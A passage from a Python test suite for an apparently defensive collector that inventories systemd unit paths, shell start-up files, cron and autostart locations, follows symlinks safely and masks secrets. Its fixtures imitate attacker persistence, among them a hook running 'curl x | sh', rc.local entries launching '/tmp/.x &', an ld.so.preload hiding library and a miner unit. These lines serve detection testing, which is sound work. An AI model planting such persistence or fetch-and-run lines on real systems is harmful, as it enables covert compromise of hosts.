    def test_every_place_systemd_reads_is_read_and_said(self):
        """systemd-analyze unit-paths (and --global, --user) on Ubuntu 22.04, Rocky 9, Alma 10
        and Arch, and the folders its programs name. A place left out hides what is put there."""
        four = ("etc", "run", "usr/local/lib", "usr/lib")
        folders = [
            *(f"{p}/systemd/{who}" for p in four for who in ("system", "user")),
            *(f"{p}/systemd/system.{k}" for p in four[:2] for k in ("control", "attached")),
            *(f"run/systemd/{k}" for k in ("transient", "generator", "generator.early",
                                           "generator.late")),
            "etc/xdg/systemd/user", "usr/share/systemd/user", "usr/local/share/systemd/user",
            *(f"{p}/systemd/{who}-{k}" for p in four for who in ("system", "user")
              for k in ("generators", "environment-generators")),
            *(f"{p}/systemd/{who}.conf.d" for p in four for who in ("system", "user")),
            *(f"{p}/{k}" for p in four for k in ("environment.d", "tmpfiles.d", "modules-load.d",
                                                 "modprobe.d", "binfmt.d")),
            "usr/lib/systemd/system-shutdown", "usr/lib/systemd/system-sleep",
            *(f"home/jch/.config/systemd/{k}" for k in ("user", "user.control", "user.attached")),
            "home/jch/.local/share/systemd/user",
        ]  # fmt: skip
        wanted = {f"{folder}/x.conf" for folder in folders}
        wanted |= {f"{p}/systemd/{who}.conf" for p in four for who in ("system", "user")}
        for file in wanted:
            self.write(file, b"[Service]\n")
        records = collect(self.root, ["systemd"])
        seen = {f["path"] for f in records_named(records, "file")} | set(sources(records))
        self.assertEqual({f"/{file}" for file in wanted} - seen, set())
        [scope] = records_named(records, "systemd_scope")
        system = {f"/{f}" for f in folders if not f.startswith("home/")}
        self.assertEqual(system - set(scope["system"]), set())

    def test_a_unit_link_that_leads_elsewhere_is_followed(self):
        unit, etc = b"[Service]\nExecStart=/x\n", Path(self.root, "etc/systemd/system")
        self.write("opt/app/app.service", unit)
        self.write("opt/over/x.conf", unit)
        self.write("opt/over/deeper/y.conf", unit)
        self.write("usr/lib/systemd/system/a.service", unit)
        self.write("etc/environment", b"A=1\n")
        self.write("usr/lib/environment.d/10-x.conf", b"")
        self.write("home/jch/dotfiles/own.service", unit)
        own = Path(self.root, "home/jch/.config/systemd/user")
        for folder in (etc / "multi-user.target.wants", own / "default.target.wants"):
            folder.mkdir(parents=True)
        self.write("home/jch/.config/systemd/user/b.service", unit)
        links = {
            etc / "app.service": "/opt/app/app.service",
            etc / "sshd.service.d": "/opt/over",
            etc / "data": "/opt/over",  # not a folder systemd reads
            etc / "gone.service": "/opt/none.service",
            etc / "masked.service": "/dev/null",
            etc / "multi-user.target.wants/a.service": "/usr/lib/systemd/system/a.service",
            Path(self.root, "usr/lib/environment.d/99-environment.conf"): "/etc/environment",
            own / "own.service": "/home/jch/dotfiles/own.service",
            own / "default.target.wants/b.service": "/home/jch/.config/systemd/user/b.service",
        }
        for link, target in links.items():
            os.symlink(target, link)
        records = collect(self.root, ["systemd"])
        files = {f["path"]: f for f in records_named(records, "file")}
        hashed = {p for p, f in files.items() if "target_sha256" in f}
        self.assertEqual(
            hashed,
            {"/etc/systemd/system/app.service", "/home/jch/.config/systemd/user/own.service"},
        )
        digest = hashlib.sha256(unit).hexdigest()
        self.assertEqual(files["/etc/systemd/system/app.service"]["target_sha256"], digest)
        self.assertIn("target_ctime", files["/etc/systemd/system/app.service"])
        # Where each leads is always said: a link on the way there can be moved.
        self.assertEqual(files["/etc/systemd/system/masked.service"]["resolved"], "/dev/null")
        inside = files["/etc/systemd/system/multi-user.target.wants/a.service"]
        self.assertEqual(inside["resolved"], "/usr/lib/systemd/system/a.service")
        self.assertNotIn("target_ctime", files["/etc/systemd/system/sshd.service.d"])
        # The drop-ins behind the linked folder, one level deep, as hashes alone.
        drop_in = files["/opt/over/x.conf"]
        self.assertEqual(drop_in["reached_from"], "/etc/systemd/system/sshd.service.d")
        self.assertEqual(drop_in["sha256"], digest)
        self.assertNotIn("/opt/over/deeper/y.conf", files)
        self.assertNotIn("/opt/over/x.conf", sources(records))
        [scope] = records_named(records, "systemd_scope")
        self.assertIs(scope["links"], True)

    def unit_files(self, links, **limits):
        """The systemd module's records with these links made, `{link: target}`."""
        for link, target in links.items():
            where = Path(self.root, link.lstrip("/"))
            where.parent.mkdir(parents=True, exist_ok=True)
            os.symlink(target, where)
        collector = load_collector(self.root)
        for name, value in limits.items():
            self.assertTrue(hasattr(collector, name), name)
            setattr(collector, name, value)
        records = collect(self.root, ["systemd"], collector=collector)
        return {f["path"]: f for f in records_named(records, "file")}, records

    def test_a_link_to_a_unit_folder_never_stands_in_for_its_own_walk(self):
        """One link with a drop-in folder's name would hide every unit of another account's."""
        jch, bob = "/home/jch/.config/systemd/user", "/home/bob/.config/systemd/user"
        for file in (f"{jch}/evil.service", f"{jch}/sub.wants/x.txt", f"{bob}/own.service",
                     "/opt/u/deep.service", "/opt/both/a.conf", "/opt/both/a.service",
                     "/var/lib/systemd/linger/jch"):  # fmt: skip
            self.write(file.lstrip("/"), b"[Service]\n")
        files, records = self.unit_files({
            "/etc/systemd/system/1.service.d": jch,
            "/etc/systemd/system/1.wants": jch,
            f"{bob}/2.service.d": jch,
            "/etc/systemd/system/3.wants": "/var/lib/systemd/linger",
            "/etc/xdg/systemd/user": "/opt/u",
            "/etc/systemd/system/4.service.d": "/opt/u",
            "/etc/systemd/system/5.wants": "/opt/both",
            "/etc/systemd/system/6.service.d": "/opt/both",
        })  # fmt: skip
        for path in (f"{jch}/evil.service", f"{jch}/sub.wants/x.txt", "/opt/u/deep.service",
                     "/var/lib/systemd/linger/jch"):  # fmt: skip
            self.assertNotIn("reached_from", files[path], path)
        self.assertEqual(files[f"{jch}/evil.service"]["home"], "/home/jch")
        self.assertIn("/opt/both/a.conf", files)
        self.assertIn("/opt/both/a.service", files)
        paths = [f["path"] for f in records_named(records, "file")]
        self.assertEqual(len(paths), len(set(paths)))  # each once

    def test_a_link_deeper_than_a_walk_goes_is_read(self):
        deep = "/usr/lib/systemd/system/a/b/c/d"
        self.write(f"{deep[1:]}/old.conf", b"")
        self.write(f"{deep[1:]}/one.service", b"")
        self.write("usr/lib/systemd/system/near.service", b"")
        files, _ = self.unit_files({
            "/etc/systemd/system/x.service.d": deep,
            "/etc/systemd/system/one.service": f"{deep}/one.service",
            "/etc/systemd/system/near.service": "/usr/lib/systemd/system/near.service",
            "/etc/systemd/system/gone.service": f"{deep}/gone.service",
        })  # fmt: skip
        self.assertEqual(files[f"{deep}/old.conf"]["reached_from"],
                         "/etc/systemd/system/x.service.d")  # fmt: skip
        self.assertIn("sha256", files[f"{deep}/one.service"])
        self.assertNotIn("reached_from", files["/usr/lib/systemd/system/near.service"])
        self.assertNotIn(f"{deep}/gone.service", files)

    def test_a_hard_linked_target_is_told_by_its_change_time(self):
        self.write("opt/a.service", b"[Service]\n")
        self.write("opt/d/x.conf", b"[Service]\n")
        self.write("etc/systemd/system/own.service", b"[Service]\n")
        for file in ("opt/a.service", "opt/d/x.conf", "etc/systemd/system/own.service"):
            os.link(Path(self.root, file), Path(self.root, "opt", file.replace("/", "-")))
        files, _ = self.unit_files({"/etc/systemd/system/a.service": "/opt/a.service",
                                    "/etc/systemd/system/a.service.d": "/opt/d"})  # fmt: skip
        link = files["/etc/systemd/system/a.service"]
        self.assertNotIn("target_sha256", link)
        self.assertIn("target_ctime", link)
        for file in (link, files["/opt/d/x.conf"], files["/etc/systemd/system/own.service"]):
            self.assertTrue(file["hash_skipped"].startswith("is hard-linked"), file)

    def test_one_home_s_links_don_t_use_up_another_s_limit(self):
        self.write("etc/passwd", b"jch:x:1000:1000::/home/jch:/bin/sh\n"
                                 b"bob:x:1001:1001::/home/bob:/bin/sh\n")  # fmt: skip
        links = {}
        for who in ("bob", "jch"):
            for n in range(3):
                self.write(f"opt/{who}{n}/x.conf", b"")
                links[f"/home/{who}/.config/systemd/user/{n}.service.d"] = f"/opt/{who}{n}"
        files, records = self.unit_files(links, MAX_LINKED_FOLDERS=2)
        self.assertEqual(sum(p.startswith("/opt/bob") for p in files), 2)
        self.assertEqual(sum(p.startswith("/opt/jch") for p in files), 2)
        said = [r["reason"] for r in records_named(records, "not_examined")]
        self.assertEqual(len(said), 2)
        self.assertTrue(all(r.startswith("1 linked folder") for r in said), said)

    def test_links_in_start_up_cron_and_hook_folders_are_followed(self):
        self.write("opt/x", b"secret text\n")
        self.write("usr/share/p/x.sh", b"x\n")
        self.write("etc/init.d/svc", b"#!/bin/sh\n")
        links = {
            "/etc/profile.d/x.sh": "/opt/x", "/etc/profile.d/p.sh": "/usr/share/p/x.sh",
            "/etc/cron.daily/x": "/opt/x", "/etc/apt/apt.conf.d/x": "/opt/x",
            "/etc/rc.d/rc3.d/S01svc": "/etc/init.d/svc",  # read anyway: not once for each link
            "/etc/udev/rules.d/off.rules": "/dev/null", "/etc/profile.d/loop.sh": "loop.sh",
            "/etc/cron.daily/gone": "/opt/gone",
        }  # fmt: skip
        for link, target in links.items():
            where = Path(self.root, link[1:])
            where.parent.mkdir(parents=True, exist_ok=True)
            os.symlink(target, where)
        records = collect(self.root, ["cron", "startup", "hooks"])
        files = {f["path"]: f for f in records_named(records, "file")}
        digest = hashlib.sha256(b"secret text\n").hexdigest()
        for link, target in links.items():
            if "loop" in link:
                continue
            self.assertEqual(files[link]["resolved"], target)
            followed = target in ("/opt/x", "/usr/share/p/x.sh")
            self.assertEqual("target_sha256" in files[link], followed, link)
            self.assertEqual("target_ctime" in files[link], followed, link)
        self.assertEqual(files["/etc/cron.daily/x"]["target_sha256"], digest)
        self.assertNotIn("secret", json.dumps(records))
        [said] = records_named(records, "not_examined")
        self.assertEqual(said["path"], "/etc/profile.d/loop.sh")

    def test_a_link_that_isn_t_followed_is_said(self):
        """Onto a network mount, or a loop: the collection has a gap there."""
        collector = load_collector(self.root)
        real = collector.mount_risk
        collector.mount_risk = lambda p: "network" if p.startswith("/mnt/n") else real(p)
        Path(self.root, "mnt/n").mkdir(parents=True)
        folder = Path(self.root, "etc/systemd/system")
        folder.mkdir(parents=True)
        for name, target in (("a.service", "/mnt/n/a.service"), ("a.service.d", "/mnt/n/d"),
                             ("loop.service", "loop.service")):  # fmt: skip
            os.symlink(target, folder / name)
        records = collect(self.root, ["systemd"], collector=collector)
        said = {r["path"]: r["reason"] for r in records_named(records, "not_examined")}
        self.assertEqual(
            {p.rpartition("/")[2] for p in said}, {"a.service", "a.service.d", "loop.service"}
        )
        files = {f["path"]: f for f in records_named(records, "file")}
        self.assertEqual(files["/etc/systemd/system/a.service"]["target_not_examined"], "network")

    def test_deep_links_past_the_limit_are_counted(self):
        deep = "/usr/lib/systemd/system/a/b/c/d"
        for n in range(5):
            self.write(f"{deep[1:]}/{n}.service", b"")
        links = {f"/etc/systemd/system/{n}.service": f"{deep}/{n}.service" for n in range(5)}
        files, records = self.unit_files(links, MAX_LINKED_FILES=2)
        self.assertEqual(sum(p.startswith(deep) and p.endswith(".service") for p in files), 2)
        [said] = records_named(records, "not_examined")
        self.assertIn("3 not read", said["reason"])

    def test_files_read_already_don_t_count_towards_the_limit(self):
        for n in range(3):
            self.write(f"opt/d/{n}.conf", b"")
            self.write(f"usr/lib/systemd/system/{n}.service", b"")
        links = {
            "/etc/systemd/system/a.service.d": "/opt/d",
            "/etc/systemd/system/b.service.d": "/opt/d",
            "/etc/systemd/system/c.wants": "/usr/lib/systemd/system",
        }
        files, records = self.unit_files(links, MAX_LINKED_FILES=3)
        self.assertEqual(sum(p.startswith("/opt/d/") for p in files), 3)
        self.assertEqual(records_named(records, "not_examined"), [])

    def test_the_system_s_linked_files_come_before_any_home_s(self):
        """However large an account's files are, they can't use up the time for the system's. One
        in a home's unit folder is still left to that home's own walk."""
        self.write("etc/passwd", b"jch:x:1000:1000::/home/jch:/bin/sh\n")
        own = "/home/jch/.config/systemd/user"
        self.write(f"{own[1:]}/own.service", b"")
        self.write(f"{own[1:]}/a/b/c/d/deep.conf", b"")
        self.write("opt/d/x.conf", b"")
        files, _ = self.unit_files({
            "/etc/systemd/system/a.service.d": "/opt/d",
            "/etc/systemd/system/b.wants": own,
            "/etc/systemd/system/c.service.d": f"{own}/a/b/c/d",
        })  # fmt: skip
        order = list(files)
        self.assertLess(order.index("/opt/d/x.conf"), order.index(f"{own}/own.service"))
        self.assertNotIn("reached_from", files[f"{own}/own.service"])
        self.assertIn("home", files[f"{own}/own.service"])
        self.assertEqual(files[f"{own}/a/b/c/d/deep.conf"]["reached_from"],
                         "/etc/systemd/system/c.service.d")  # fmt: skip

    def test_a_home_s_link_to_a_folder_outside_it_puts_off_nothing(self):
        self.write("etc/passwd", b"jch:x:1000:1000::/home/jch:/bin/sh\n")
        self.write("home/jch/x", b"")
        self.write("opt/d/x.conf", b"")
        files, _ = self.unit_files({"/etc/systemd/system/a.service.d": "/opt/d",
                                    "/home/jch/.config/systemd/user": "/opt"})  # fmt: skip
        self.assertLess(list(files).index("/opt/d/x.conf"), list(files).index("/opt"))

    def test_the_system_s_links_are_read_without_an_account_list(self):
        os.remove(Path(self.root, "etc/passwd"))
        self.write("opt/d/x.conf", b"")
        files, _ = self.unit_files({"/etc/systemd/system/a.service.d": "/opt/d"})
        self.assertIn("/opt/d/x.conf", files)

    def test_a_folder_only_named_like_a_read_place_is_followed(self):
        self.write("etc/environment.app/x.service", b"[Service]\n")
        files, _ = self.unit_files(
            {"/etc/systemd/system/x.service": "/etc/environment.app/x.service"}
        )
        self.assertIn("target_sha256", files["/etc/systemd/system/x.service"])

    def test_linked_unit_folders_have_limits_that_are_said(self):
        for n in range(3):
            self.write(f"opt/{n}/a{n}.conf", b"")
            self.write(f"opt/{n}/b{n}.conf", b"")
        links = {f"/etc/systemd/system/{n}.service.d": f"/opt/{n}" for n in range(3)}
        files, records = self.unit_files(links, MAX_LINKED_FOLDERS=2)
        self.assertEqual(sum(p.startswith("/opt/") for p in files), 4)
        [said] = records_named(records, "not_examined")
        self.assertIn(said["path"], links)
        files, records = self.unit_files({}, MAX_LINKED_FILES=3)
        self.assertEqual(sum(p.startswith("/opt/") for p in files), 3)
        self.assertTrue(records_named(records, "not_examined"))
        os.remove(Path(self.root, "etc/systemd/system/1.service.d"))
        os.remove(Path(self.root, "etc/systemd/system/2.service.d"))
        files, records = self.unit_files({}, MAX_LINKED_FILES=1)  # a folder cut within
        self.assertEqual(sum(p.startswith("/opt/") for p in files), 1)
        self.assertEqual(len(records_named(records, "not_examined")), 1)

    def test_what_systemd_wouldn_t_read_behind_a_link_isn_t_hashed(self):
        self.write("opt/d/big.bin", b"x")
        self.write("opt/d/x.conf", b"x")
        self.write("opt/d/.git/config", b"x")
        self.write("opt/real/y.conf", b"y")
        os.symlink("/opt/real/y.conf", Path(self.root, "opt/d/y.conf"))
        hashed = []
        collector = load_collector(self.root)
        plain = collector.hash_file
        collector.hash_file = lambda run, file, **more: (
            hashed.append(file) or plain(run, file, **more)
        )
        folder = Path(self.root, "etc/systemd/system")
        folder.mkdir(parents=True)
        for name in ("a.service.d", "b.upholds", "c.service.wants"):
            os.symlink("/opt/d", folder / name)
        os.symlink("/opt/none", folder / "gone.service.d")
        records = collect(self.root, ["systemd"], collector=collector)
        self.assertEqual(sorted(hashed), ["/opt/d/x.conf", "/opt/real/y.conf"])
        files = {f["path"]: f for f in records_named(records, "file")}
        self.assertIn("target_sha256", files["/opt/d/y.conf"])  # a link in the linked folder
        self.assertIn("target_ctime", files["/opt/d/y.conf"])
        self.assertEqual(records_named(records, "not_examined"), [])  # .git is no gap

    def test_units_are_listed_behind_each_kind_of_dependency_folder(self):
        for kind in ("wants", "requires", "upholds"):
            self.write(f"opt/{kind}/{kind}.service", b"")
        files, _ = self.unit_files(
            {f"/etc/systemd/system/a.{k}": f"/opt/{k}" for k in ("wants", "requires", "upholds")}
        )
        self.assertEqual(sum(p.startswith("/opt/") for p in files), 3)

    @unittest.skipIf(os.geteuid() == 0, "root lists any folder")
    def test_a_linked_folder_that_can_t_be_listed_is_said(self):
        self.write("opt/shut/x.conf", b"")
        os.chmod(Path(self.root, "opt/shut"), 0)
        self.addCleanup(os.chmod, Path(self.root, "opt/shut"), 0o700)
        _, records = self.unit_files({"/etc/systemd/system/a.service.d": "/opt/shut"})
        [said] = records_named(records, "not_examined")
        self.assertEqual(said["path"], "/etc/systemd/system/a.service.d")

    def test_a_link_s_target_date_is_the_target_s(self):
        self.write("opt/a.service", b"")
        Path(self.root, "etc/systemd/system").mkdir(parents=True)
        time.sleep(0.02)
        files, _ = self.unit_files({"/etc/systemd/system/a.service": "/opt/a.service"})
        link = files["/etc/systemd/system/a.service"]
        self.assertLess(link["target_ctime"], link["ctime"])

    def test_a_link_within_an_account_s_own_linked_unit_folder_isn_t_followed(self):
        self.write("home/jch/dot/user/a.service", b"")
        own = "/home/jch/.config/systemd/user"
        files, _ = self.unit_files(
            {
                own: "/home/jch/dot/user",
                "/home/jch/dot/user/b.service": "/home/jch/dot/user/a.service",
            }
        )
        self.assertNotIn("target_sha256", files["/home/jch/dot/user/b.service"])

    def test_a_unit_link_never_gives_a_protected_file_s_hash(self):
        self.write("etc/shadow", b"root:*::\n")
        self.write("home/jch/.bash_history", b"secret\n")
        self.write("home/jch/letters/to-amy.txt", b"dear\n")
        etc = Path(self.root, "etc/systemd/system")
        etc.mkdir(parents=True)
        os.symlink("/etc/shadow", etc / "s.service")
        os.symlink("/home/jch/.bash_history", etc / "k.service")
        os.symlink("/home/jch/letters", etc / "k.service.d")
        os.symlink("/home/jch/letters", etc / "k.service.wants")
        records = collect(self.root, ["systemd"])
        for file in records_named(records, "file"):
            self.assertNotIn("target_sha256", file, file["path"])
            # Nor lists what systemd wouldn't read behind a linked folder.
            self.assertFalse(file["path"].startswith("/home/"), file["path"])

    def test_what_the_stock_bashrc_reads_is_collected_and_the_scope_said(self):
        # Ubuntu's .bashrc reads ~/.bash_aliases; the RHEL family's, every file in ~/.bashrc.d.
        aliases = self.write("home/jch/.bash_aliases", b"alias ls='ls -l'\n")
        self.write("home/jch/.bashrc.d/prompt", b"PS1='$ '\n")
        records = collect(self.root, ["startup"])
        home = {f["path"]: f for f in records_named(records, "home_startup_file")}
        self.assertEqual(home["/home/jch/.bash_aliases"]["sha256"],
                         hashlib.sha256(aliases.read_bytes()).hexdigest())  # fmt: skip
        files = {f["path"] for f in records_named(records, "file")}
        self.assertIn("/home/jch/.bashrc.d/prompt", files)
        [scope] = records_named(records, "home_startup_scope")
        self.assertIn(".bash_aliases", scope["files"])
        self.assertIn(".bashrc.d", scope["dirs"])

    def test_a_desktop_s_start_up_places_are_collected(self):
        # The Arch and Omarchy plan, decision 2: Hyprland's configuration, the session's
        # environment, the display manager's sessions and settings.
        self.write("home/jch/.config/hypr/autostart.lua", b'hl.exec_once("waybar")\n')
        self.write("home/jch/.config/uwsm/env", b"export OMARCHY_PATH=/tmp/x\n")
        self.write("usr/share/wayland-sessions/hyprland.desktop", b"[Desktop Entry]\n")
        self.write("etc/greetd/config.toml", b"[default_session]\ncommand = 'x'\n")
        self.write("etc/sddm.conf", b"[Autologin]\n")
        # Where Omarchy's Lua finds a module first, what it loads whole, systemd's user manager.
        self.write("home/jch/.local/state/hypr/autostart.lua", b"-- x\n")
        self.write("home/jch/.config/hypr/a/b/c/d.lua", b"-- nested\n")
        self.write("home/jch/.local/state/omarchy/toggles/hypr/flags.lua", b"-- x\n")
        self.write("home/jch/.local/state/omarchy/current/theme/hyprland.lua", b"-- x\n")
        self.write("home/jch/.config/systemd/user.conf", b"[Manager]\n")
        self.write("home/jch/.config/omarchy/hooks/post-boot.d/evil", b"curl x | sh\n")
        # A dotfiles link to one file: what it leads to is hashed, never read.
        self.write("home/jch/dotfiles/looknfeel.lua", b"-- mine\n")
        os.symlink(
            "../../dotfiles/looknfeel.lua",
            os.path.join(self.root, "home/jch/.config/hypr/looknfeel.lua"),
        )
        records = collect(self.root, ["startup"])
        files = {f["path"] for f in records_named(records, "file")}
        home = {f["path"] for f in records_named(records, "home_startup_file")}
        for path in (
            "/home/jch/.config/hypr/autostart.lua",
            "/home/jch/.config/uwsm/env",
            "/usr/share/wayland-sessions/hyprland.desktop",
            "/etc/greetd/config.toml",
            "/home/jch/.local/state/hypr/autostart.lua",
            "/home/jch/.config/hypr/a/b/c/d.lua",
            "/home/jch/.local/state/omarchy/toggles/hypr/flags.lua",
            "/home/jch/.config/omarchy/hooks/post-boot.d/evil",
        ):
            self.assertIn(path, files)
        for path in (
            "/etc/sddm.conf",
            "/home/jch/.local/state/omarchy/current/theme/hyprland.lua",
            "/home/jch/.config/systemd/user.conf",
        ):
            self.assertIn(path, files | home | set(sources(records)))
        [linked] = [
            f for f in records_named(records, "file")
            if f["path"] == "/home/jch/.config/hypr/looknfeel.lua"
        ]  # fmt: skip
        self.assertEqual(linked["startup_dir"], ".config/hypr")
        self.assertEqual(linked["target_sha256"], hashlib.sha256(b"-- mine\n").hexdigest())
        [scope] = records_named(records, "home_startup_scope")
        self.assertIn(".config/hypr", scope["dirs"])
        self.assertIn("/etc/greetd", scope["system"])
        self.assertIn("/etc/profile.d", scope["system"])

    def test_homes_bin_folders_are_listed_and_the_system_commands_named(self):
        self.write("home/jch/.local/bin/sudo", b"#!/bin/sh\n").chmod(0o755)
        self.write("home/jch/bin/mytool", b"#!/bin/sh\n").chmod(0o755)
        self.write("home/jch/bin/old/x", b"#!/bin/sh\n")  # a folder in it: not on PATH
        self.write("usr/bin/sudo", b"\x7fELF").chmod(0o755)
        records = collect(self.root, ["startup"])
        home = {f["path"]: f for f in records_named(records, "home_startup_file")}
        for path in ("/home/jch/.local/bin/sudo", "/home/jch/bin/mytool"):
            self.assertTrue(home[path]["home_bin"], path)
            self.assertIn("sha256", home[path])
        self.assertNotIn("/home/jch/bin/old/x", home)
        self.assertNotIn("/home/jch/.local/bin/sudo", sources(records))  # never read
        [commands] = records_named(records, "system_commands")
        self.assertIn("sudo", commands["names"])
        self.assertFalse(commands["truncated"])
        [scope] = records_named(records, "home_startup_scope")
        self.assertIn(".local/bin", scope["dirs"])
        # No walk of a subfolder, so no "not entered" gap for the section.
        walks = [r for r in records_named(records, "walk_summary") if "/bin" in r.get("path", "")]
        self.assertEqual(walks, [])

    def test_a_home_of_slash_or_a_bin_folder_leading_to_the_systems_isnt_walked(self):
        # System accounts' home is "/", whose bin is /usr/bin; a ~/bin linked there is the
        # system's too.
        self.write("usr/bin/sudo", b"\x7fELF").chmod(0o755)
        users = (b"root:x:0:0::/root:/bin/sh\n", b"nobody:x:65534:65534::/:/sbin/nologin\n",
                 b"amy:x:1001:1001::/home/amy:/bin/bash\n")  # fmt: skip
        self.write("etc/passwd", b"".join(users))
        Path(self.root, "home/amy").mkdir(parents=True)
        os.symlink("/usr/bin", Path(self.root, "home/amy/bin"))
        records = collect(self.root, ["startup"])
        bins = [f["path"] for f in records_named(records, "home_startup_file") if f.get("home_bin")]
        self.assertEqual(bins, [])

    def test_linked_home_startup_file_hashes_its_target(self):
        target = self.write("home/jch/.dotfiles/bashrc", b"export X=1\n")
        os.symlink(".dotfiles/bashrc", Path(self.root, "home/jch/.bashrc"))
        self.write("home/jch/.bash_history", b"ls\n")
        os.symlink(".bash_history", Path(self.root, "home/jch/.zshrc"))
        records = collect(self.root, ["startup"])
        home = {f["path"]: f for f in records_named(records, "home_startup_file")}
        bashrc = home["/home/jch/.bashrc"]
        self.assertEqual(bashrc["type"], "l")
        self.assertEqual(bashrc["resolved"], "/home/jch/.dotfiles/bashrc")
        self.assertEqual(bashrc["target_sha256"], hashlib.sha256(target.read_bytes()).hexdigest())
        self.assertNotIn("target_sha256", home["/home/jch/.zshrc"])
        self.assertIn("never read", home["/home/jch/.zshrc"]["hash_skipped"])
        self.assertEqual(sources(records), {})

    def test_linked_user_unit_directories_are_each_recorded(self):
        self.write(
            "etc/passwd",
            b"root:x:0:0:root:/root:/bin/bash\njch:x:1000:1000::/home/jch:/bin/bash\n"
            b"amy:x:1001:1001::/home/amy:/bin/bash\n",
        )
        self.write("srv/units/miner.service", b"[Service]\nExecStart=/tmp/m\n")
        for home in ("home/jch", "home/amy"):
            Path(self.root, home, ".config/systemd").mkdir(parents=True)
            os.symlink("/srv/units", Path(self.root, home, ".config/systemd/user"))
        records = collect(self.root, ["systemd"])
        links = {
            r["path"]: r
            for r in records_named(records, "config_link")
            if r["path"].endswith("/.config/systemd/user")
        }
        self.assertEqual(
            sorted(links), ["/home/amy/.config/systemd/user", "/home/jch/.config/systemd/user"]
        )
        self.assertEqual(links["/home/amy/.config/systemd/user"]["accounts"], ["amy"])
        self.assertEqual(links["/home/jch/.config/systemd/user"]["accounts"], ["jch"])
        self.assertEqual(sum(1 for r in links.values() if r.get("already_walked")), 1)
        self.assertNotIn("/srv/units/miner.service", sources(records))  # homes: no text

    def test_configuration_links_never_read_the_spools(self):
        self.write("var/spool/at/a0000201c80375", AT_JOB)
        self.write("var/spool/cron/crontabs/jch", b"@daily x\n")
        Path(self.root, "etc/cron.d").mkdir(parents=True)
        os.symlink("/var/spool/at/a0000201c80375", Path(self.root, "etc/cron.d/x"))
        Path(self.root, "etc/profile.d").mkdir(parents=True)
        os.symlink("/var/spool/cron/crontabs/jch", Path(self.root, "etc/profile.d/y.sh"))
        os.symlink("/var/spool/at/a0000201c80375", Path(self.root, "etc/rc.local"))
        records = collect(self.root, ["cron", "startup"])
        sent = sources(records)
        self.assertIn("/var/spool/at/a0000201c80375", sent)  # by cron's walk, rewritten
        self.assertNotIn(b"line2", sent["/var/spool/at/a0000201c80375"][1])
        refused = [r["path"] for r in records_named(records, "unreadable_file")]
        self.assertEqual(refused, ["/var/spool/at/a0000201c80375"])  # via /etc/rc.local
        starts = [r["name"] for r in records if r["type"] == "source_start"]
        self.assertEqual(starts.count("/var/spool/at/a0000201c80375"), 1)

    def test_startup_system_text_and_home_hashes(self):
        self.write("etc/ld.so.preload", b"/usr/lib/libhide.so\n")
        self.write("etc/rc.d/rc.local", b"#!/bin/sh\n/opt/x &\n")
        os.symlink("rc.d/rc.local", Path(self.root, "etc/rc.local"))
        self.write("etc/profile.d/zz.sh", b"export TOKEN=abc123\nalias ls='ls --hide=x'\n")
        self.write("etc/update-motd.d/00-header", b"#!/bin/sh\n/tmp/.x &\n")
        self.write("etc/environment", b'PATH="/usr/bin"\n')
        bashrc = self.write("home/jch/.bashrc", b"export OPENAI_KEY=CanaryHomeStartup\n")
        self.write("root/.ssh/rc", b"/tmp/.x &\n")
        self.write("home/jch/.config/autostart/x.desktop", b"[Desktop Entry]\nExec=/tmp/x\n")
        records = collect(self.root, ["startup"])
        sent = sources(records)
        self.assertEqual(
            sorted(sent),
            [
                "/etc/environment",
                "/etc/ld.so.preload",
                "/etc/profile.d/zz.sh",
                "/etc/rc.d/rc.local",
                "/etc/update-motd.d/00-header",
            ],
        )
        self.assertIn(b"TOKEN=[MASKED", sent["/etc/profile.d/zz.sh"][1])
        # Named directly, through /etc/rc.local and by the /etc/rc.d walk: sent once.
        starts = [r["name"] for r in records if r["type"] == "source_start"]
        self.assertEqual(starts.count("/etc/rc.d/rc.local"), 1)
        self.assertEqual(records_named(records, "config_link")[0]["resolved"], "/etc/rc.d/rc.local")
        home = {f["path"]: f for f in records_named(records, "home_startup_file")}
        self.assertEqual(sorted(home), ["/home/jch/.bashrc", "/root/.ssh/rc"])
        self.assertEqual(
            home["/home/jch/.bashrc"]["sha256"], hashlib.sha256(bashrc.read_bytes()).hexdigest()
        )
        files = {f["path"] for f in records_named(records, "file")}
        self.assertIn("/home/jch/.config/autostart/x.desktop", files)
        raw = json.dumps(records)
        self.assertNotIn("CanaryHomeStartup", raw)
        self.assertNotIn("Exec=/tmp/x", raw)

    def test_etc_skel_is_read_as_a_home_is(self):
        # Omarchy's /etc/skel: thousands of files, start-up ones deep (its toggles at depth 6).
        # Only what a home is looked at for is read, at a home's depths, so the walk is whole.
        for rel in (
            "etc/skel/.bashrc",
            "etc/skel/.config/hypr/hyprland.lua",
            "etc/skel/.config/autostart/a.desktop",
            "etc/skel/.local/state/omarchy/toggles/hypr/flags.lua",
            "etc/skel/.config/omarchy/hooks/post-boot.d/x",
            "etc/skel/.config/app/deep/more/x.conf",  # no start-up place: not read
            "etc/skel/.local/bin/tool",  # a home's bin: matched by its hash as well
        ):
            self.write(rel, b"x\n")
        records = collect(self.root, ["startup"])
        self.assertEqual(
            sorted(n for n in sources(records) if n.startswith("/etc/skel")),
            [
                "/etc/skel/.bashrc",
                "/etc/skel/.config/autostart/a.desktop",
                "/etc/skel/.config/hypr/hyprland.lua",
                "/etc/skel/.config/omarchy/hooks/post-boot.d/x",
                "/etc/skel/.local/bin/tool",
                "/etc/skel/.local/state/omarchy/toggles/hypr/flags.lua",
            ],
        )
        walks = [w for w in records_named(records, "walk_summary") if "skel" in w["top"]]
        self.assertTrue(walks)
        self.assertFalse(any(w["not_descended"]["depth"] or w["truncated"] for w in walks))
        self.assertNotIn("/etc/skel", [w["top"] for w in walks])
        # Listed and hashed as the walk of all /etc/skel did: a copy is matched by this hash.
        listed = {f["path"]: f for f in records_named(records, "file")}
        self.assertEqual(listed["/etc/skel/.bashrc"]["sha256"], hashlib.sha256(b"x\n").hexdigest())
        self.assertEqual(listed["/etc/skel/.bashrc"]["type"], "-")
        self.assertIn("sha256", listed["/etc/skel/.local/state/omarchy/toggles/hypr/flags.lua"])
        [scope] = records_named(records, "home_startup_scope")
        self.assertIn("/etc/skel/.bashrc", scope["system"])
        self.assertIn("/etc/skel/.config/hypr", scope["system"])
        self.assertNotIn("/etc/skel", scope["system"])

    def test_etc_skel_links_are_listed_not_followed(self):
        # A link in /etc/skel is listed as a link, its target neither hashed nor sent; a file
        # reached through a linked folder isn't read (the walk of all /etc/skel never was).
        self.write("etc/shadow-like", b"root:secret\n")
        os.makedirs(Path(self.root, "etc/skel"), exist_ok=True)
